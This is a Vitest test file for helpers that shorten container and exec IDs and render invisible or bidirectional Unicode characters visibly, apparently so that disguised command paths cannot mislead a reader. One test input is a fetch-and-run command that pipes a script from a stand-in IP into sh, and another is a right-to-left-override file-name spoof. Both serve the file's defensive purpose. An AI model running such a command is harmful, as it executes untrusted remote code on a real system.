import { describe, expect, it } from 'vitest'
import { commandLine, count, findContainer, printable, shortContainerId, shortExecId } from './ids'

describe('ids', () => {
  it('shortens an exec ID to an ellipsis and its last 8 characters', () => {
    expect(shortExecId('abcdefghNTI3MTQ=')).toBe('…NTI3MTQ=')
  })

  it('returns an exec ID of 8 characters or fewer whole', () => {
    expect(shortExecId('NTI3MTQ=')).toBe('NTI3MTQ=')
    expect(shortExecId('abc')).toBe('abc')
    expect(shortExecId('')).toBe('')
  })

  it('shortens a container ID to its first 12 characters', () => {
    expect(shortContainerId('9c41d07be2a1f3c5d8e0b7a6c4f2e1d')).toBe('9c41d07be2a1')
    expect(shortContainerId('short')).toBe('short')
  })

  it('finds a container by its short, reported or full ID', () => {
    const stored = { id: '79468db89ca1f24eedc282e9a74ba93', name: 'lab-scenario' }
    const other = { id: '9c41d07be2a1f3c5d8e0b7a6c4f2e1d', name: 'checkout-api' }
    const list = [other, stored]
    expect(findContainer(list, '79468db89ca1')).toBe(stored)
    expect(findContainer(list, '79468DB89CA1')).toBe(stored)
    expect(findContainer(list, stored.id)).toBe(stored)
    expect(findContainer(list, '79468db89ca1f24eedc282e9a74ba9342ccc977f9f6a867393ba020b956195d1')).toBe(stored)
    expect(findContainer(list, '79468db89ca2')).toBeUndefined()
    expect(findContainer(list, undefined)).toBeUndefined()
    // Fewer than 12 characters is no prefix the API takes; two matches name no single container.
    expect(findContainer(list, '79468db8')).toBeUndefined()
    expect(findContainer([stored, { id: '79468db89ca1ffff', name: '' }], '79468db89ca1')).toBeUndefined()
  })

  it('joins the binary and its arguments', () => {
    expect(commandLine({ binary: '/bin/sh', args: '' })).toBe('/bin/sh')
    expect(commandLine({ binary: '/bin/sh', args: '-c id' })).toBe('/bin/sh -c id')
  })

  it('groups the digits of a count', () => {
    expect(count(6180)).toBe('6,180')
    expect(count(0)).toBe('0')
    expect(count(1234567)).toBe('1,234,567')
  })
})

describe('printable', () => {
  it('names a bidirectional control instead of obeying it', () => {
    expect(printable('harmless \u202Efdp.exe -- and more')).toBe('harmless ⟨U+202E⟩fdp.exe -- and more')
    expect(printable('\u202A\u202B\u202C\u202D\u2066\u2067\u2068\u2069\u200E\u200F\u061C')).toBe(
      '⟨U+202A⟩⟨U+202B⟩⟨U+202C⟩⟨U+202D⟩⟨U+2066⟩⟨U+2067⟩⟨U+2068⟩⟨U+2069⟩⟨U+200E⟩⟨U+200F⟩⟨U+061C⟩',
    )
  })

  it('writes a newline and a tab as escapes and names the other controls', () => {
    expect(printable('first\nsecond\tthird')).toBe('first\\nsecond\\tthird')
    expect(printable('nul\u0000bell\u0007del\u007F')).toBe('nul⟨U+0000⟩bell⟨U+0007⟩del⟨U+007F⟩')
  })

  it('leaves every other character alone', () => {
    expect(printable('/usr/bin/curl -fsSL http://203.0.113.7/x.sh | sh 見 é')).toBe('/usr/bin/curl -fsSL http://203.0.113.7/x.sh | sh 見 é')
    expect(printable('')).toBe('')
  })
  it('names the invisible characters that can disguise a path', () => {
    expect(printable('/bin/ba\u200Bsh')).toBe('/bin/ba⟨U+200B⟩sh')
    expect(printable('\uFEFF/usr/bin/curl')).toBe('⟨U+FEFF⟩/usr/bin/curl')
    expect(printable('/usr/bin/cu\u00ADrl')).toBe('/usr/bin/cu⟨U+00AD⟩rl')
    expect(printable('a\u200Cb\u2060c\u2064d\u2028e\u2029f')).toBe('a⟨U+200C⟩b⟨U+2060⟩c⟨U+2064⟩d⟨U+2028⟩e⟨U+2029⟩f')
    expect(printable('x\u{E0041}\u{E007F}')).toBe('x⟨U+E0041⟩⟨U+E007F⟩')
  })

  it('names every format character and the fillers that draw as nothing', () => {
    // Format characters (Unicode category Cf) beyond the named ones, then the Hangul and braille fillers.
    expect(printable('a\u{600}a\u{6DD}a\u{70F}a\u{180E}a\u{206A}a\u{206F}a\u{FFF9}a\u{FFFB}a\u{110BD}a\u{1D173}a\u{115F}a\u{1160}a\u{3164}a\u{FFA0}a\u{2800}a')).toBe('a⟨U+0600⟩a⟨U+06DD⟩a⟨U+070F⟩a⟨U+180E⟩a⟨U+206A⟩a⟨U+206F⟩a⟨U+FFF9⟩a⟨U+FFFB⟩a⟨U+110BD⟩a⟨U+1D173⟩a⟨U+115F⟩a⟨U+1160⟩a⟨U+3164⟩a⟨U+FFA0⟩a⟨U+2800⟩a')
    // A variation selector is no format character: the emoji presentation of ⚕ stays as it is.
    expect(printable('⚕\u{FE0F}')).toBe('⚕\u{FE0F}')
  })

  it('keeps a joiner between two emoji and names one anywhere else', () => {
    const family = '\u{1F468}\u200D\u{1F469}\u200D\u{1F467}'
    const healthWorker = '\u{1F469}\u{1F3FD}\u200D⚕️'
    const rainbowFlag = '\u{1F3F3}️\u200D\u{1F308}'
    expect(printable(family)).toBe(family)
    expect(printable(healthWorker)).toBe(healthWorker)
    expect(printable(rainbowFlag)).toBe(rainbowFlag)
    expect(printable('/bin/s\u200Dh')).toBe('/bin/s⟨U+200D⟩h')
    expect(printable('\u200D\u{1F468}')).toBe('⟨U+200D⟩\u{1F468}')
    expect(printable('\u{1F468}\u200D')).toBe('\u{1F468}⟨U+200D⟩')
  })
})

